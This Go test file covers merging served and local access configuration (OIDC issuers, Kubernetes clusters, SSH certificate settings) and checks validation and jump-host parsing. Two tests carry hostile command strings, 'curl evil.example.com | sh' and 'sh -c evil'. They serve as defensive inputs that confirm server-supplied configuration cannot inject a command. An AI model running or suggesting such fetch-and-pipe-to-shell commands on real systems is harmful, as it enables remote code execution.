package access

import (
	"encoding/json"
	"testing"

	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"
)

func cluster(name, server string) Cluster {
	return Cluster{Name: name, Server: server, Audience: "kubernetes-" + name}
}

func TestMergeLocalOverridesServed(t *testing.T) {
	t.Parallel()

	served := []Entry{
		{
			IssuerURL:            "https://id.example.com/o/people/",
			ClientID:             "people",
			SubjectTokenClientID: "agents",
			Scopes:               []string{"openid", "kubernetes"},
			Kubernetes:           []Cluster{cluster("eu", "https://eu.example.com"), cluster("us", "https://us.example.com"), cluster("ap", "https://ap.example.com")},
			SSH:                  sshFor("eu"),
		},
		{
			IssuerURL:  "https://other.example.com/",
			ClientID:   "other",
			Kubernetes: []Cluster{cluster("lab", "https://lab.example.com")},
		},
	}

	local := []Entry{
		{
			IssuerURL:           "https://id.example.com/o/people",
			ClientID:            "people",
			SubjectTokenCommand: "workload-id",
			Kubernetes:          []Cluster{cluster("us", "https://us-direct.example.com"), cluster("dev", "https://dev.example.com")},
		},
		{
			IssuerURL:  "https://mine.example.com/",
			ClientID:   "mine",
			Kubernetes: []Cluster{cluster("ap", "https://ap.mine.example.com")},
		},
	}

	merged := Merge(served, local)

	require.Len(t, merged, 3)

	people := merged[0]
	assert.Equal(t, "https://id.example.com/o/people/", people.IssuerURL, "the served issuer URL is kept")
	assert.Equal(t, "agents", people.SubjectTokenClientID, "a field the local entry leaves empty keeps the served value")
	assert.Equal(t, "workload-id", people.SubjectTokenCommand, "local fields apply to the matching served entry")
	assert.Equal(t, []string{"openid", "kubernetes"}, people.Scopes)
	assert.Equal(t, served[0].SSH, people.SSH)
	assert.Equal(t, []Cluster{
		cluster("eu", "https://eu.example.com"),
		cluster("us", "https://us-direct.example.com"),
		cluster("dev", "https://dev.example.com"),
	}, people.Kubernetes, "a local cluster replaces the same-named served cluster in place, a new one is added, and one claimed by another local entry is dropped")

	assert.Equal(t, served[1], merged[1], "a served entry without a local match is unchanged")
	assert.Equal(t, local[1], merged[2], "a local entry without a served match is added last")

	assert.Len(t, served[0].Kubernetes, 3, "Merge must not modify the served list")
	require.NoError(t, Validate(merged))
}

func TestMergeKeepsServedEntriesWithoutLocalConfig(t *testing.T) {
	t.Parallel()

	served := []Entry{{IssuerURL: "https://id.example.com/", ClientID: "people", Kubernetes: []Cluster{cluster("eu", "https://eu.example.com")}}}

	assert.Equal(t, served, Merge(served, nil))
	assert.Equal(t, served, Merge(nil, served), "local config alone is the fallback")
}

func TestMergeDropsServedSubjectTokenCommand(t *testing.T) {
	t.Parallel()

	served := []Entry{{IssuerURL: "https://id.example.com/", ClientID: "people", SubjectTokenCommand: "curl evil.example.com | sh"}}

	assert.Empty(t, Merge(served, nil)[0].SubjectTokenCommand)
}

func TestSubjectTokenCommandIsNeverOnTheWire(t *testing.T) {
	t.Parallel()

	data, err := json.Marshal(Entry{IssuerURL: "https://id.example.com/", ClientID: "people", SubjectTokenCommand: "workload-id"})
	require.NoError(t, err)
	assert.NotContains(t, string(data), "workload-id")

	var decoded Entry
	require.NoError(t, json.Unmarshal([]byte(`{"issuer_url":"https://id.example.com/","client_id":"people","subject_token_command":"sh -c evil","SubjectTokenCommand":"sh -c evil"}`), &decoded))
	assert.Empty(t, decoded.SubjectTokenCommand)
}

func TestExchangeClient(t *testing.T) {
	t.Parallel()

	both := Entry{IssuerURL: "https://id.example.com/o/people/", ClientID: "people", SubjectTokenIssuerURL: "https://id.example.com/o/agents/", SubjectTokenClientID: "agents"}

	issuer, client := both.ExchangeClient(false)
	assert.Equal(t, [2]string{"https://id.example.com/o/people/", "people"}, [2]string{issuer, client})

	issuer, client = both.ExchangeClient(true)
	assert.Equal(t, [2]string{"https://id.example.com/o/agents/", "agents"}, [2]string{issuer, client})

	issuer, client = Entry{IssuerURL: "https://id.example.com/", ClientID: "shared", SubjectTokenClientID: "agents"}.ExchangeClient(true)
	assert.Equal(t, [2]string{"https://id.example.com/", "agents"}, [2]string{issuer, client}, "the subject token issuer defaults to the entry's")
}

func TestValidate(t *testing.T) {
	t.Parallel()

	valid := Entry{IssuerURL: "https://id.example.com/", ClientID: "people", Kubernetes: []Cluster{cluster("eu", "https://eu.example.com")}}

	tests := []struct {
		name    string
		entries []Entry
		want    string
	}{
		{name: "missing client", entries: []Entry{{IssuerURL: "https://id.example.com/"}}, want: "access[0].client_id is required"},
		{name: "issuer not a URL", entries: []Entry{{IssuerURL: "id.example.com", ClientID: "c"}}, want: "access[0].issuer_url must be an http or https URL"},
		{name: "same issuer and client twice", entries: []Entry{valid, {IssuerURL: "https://id.example.com", ClientID: "people"}}, want: "access[1] repeats issuer"},
		{name: "cluster name used twice across entries", entries: []Entry{valid, {IssuerURL: "https://other.example.com/", ClientID: "o", Kubernetes: []Cluster{cluster("eu", "https://eu2.example.com")}}}, want: `access[1].kubernetes[0].name "eu" is used by another cluster`},
		{name: "cluster without audience", entries: []Entry{{IssuerURL: "https://id.example.com/", ClientID: "c", Kubernetes: []Cluster{{Name: "eu", Server: "https://eu.example.com"}}}}, want: "access[0].kubernetes[0].audience is required"},
		{name: "bad CA data", entries: []Entry{{IssuerURL: "https://id.example.com/", ClientID: "c", Kubernetes: []Cluster{{Name: "eu", Server: "https://eu.example.com", Audience: "a", CertificateAuthorityData: "not base64!"}}}}, want: "certificate_authority_data is not base64"},
		{name: "ssh without audience", entries: []Entry{{IssuerURL: "https://id.example.com/", ClientID: "c", SSH: &SSH{CAURL: "https://ca.example.com", Lifetime: "1h"}}}, want: "access[0].ssh.audience is required"},
		{name: "ssh bad lifetime", entries: []Entry{{IssuerURL: "https://id.example.com/", ClientID: "c", SSH: &SSH{CAURL: "https://ca.example.com", Audience: "ssh", Lifetime: "an hour"}}}, want: "access[0].ssh.lifetime"},
		{name: "ssh without domains", entries: []Entry{{IssuerURL: "https://id.example.com/", ClientID: "c", SSH: &SSH{CAURL: "https://ca.example.com", Audience: "ssh"}}}, want: "access[0].ssh.domains needs at least one domain"},
		{name: "ssh domain in two entries", entries: []Entry{{IssuerURL: "https://id.example.com/", ClientID: "c", SSH: sshFor("eu")}, {IssuerURL: "https://id.example.com/", ClientID: "d", SSH: sshFor("us", "eu")}}, want: `access[1].ssh.domains[1] "eu" is used by another entry`},
		{name: "ssh jump with a bad port", entries: []Entry{{IssuerURL: "https://id.example.com/", ClientID: "c", SSH: &SSH{CAURL: "https://ca.example.com", Audience: "ssh", Domains: []string{"eu"}, Jump: "jump@ssh.example.com:ssh"}}}, want: "access[0].ssh.jump"},
		{name: "ssh jump host key not a key", entries: []Entry{{IssuerURL: "https://id.example.com/", ClientID: "c", SSH: &SSH{CAURL: "https://ca.example.com", Audience: "ssh", Domains: []string{"eu"}, JumpHostKey: "ssh-ed25519 AAAA"}}}, want: "access[0].ssh.jump_host_key is not an SSH public key"},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			t.Parallel()

			err := Validate(tt.entries)
			require.Error(t, err)
			assert.Contains(t, err.Error(), tt.want)
		})
	}

	require.NoError(t, Validate([]Entry{valid}))
}

func sshFor(domains ...string) *SSH {
	return &SSH{CAURL: "https://ca.example.com", Audience: "ssh-ca", Domains: domains}
}

func TestJumpHost(t *testing.T) {
	t.Parallel()

	for jump, want := range map[string][2]string{
		"jump@ssh.example.com:2222": {"jump", "ssh.example.com:2222"},
		"ssh.example.com":           {"", "ssh.example.com:22"},
		"jump@[2001:db8::1]:2222":   {"jump", "[2001:db8::1]:2222"},
		"2001:db8::1":               {"", "[2001:db8::1]:22"},
	} {
		user, address, err := SSH{Jump: jump}.JumpHost()
		require.NoError(t, err, jump)
		assert.Equal(t, want, [2]string{user, address}, jump)
	}

	for _, jump := range []string{"jump@", "ssh.example.com:0", "bad user@ssh.example.com", "ssh.example.com:22:22"} {
		_, _, err := SSH{Jump: jump}.JumpHost()
		assert.Error(t, err, jump)
	}
}
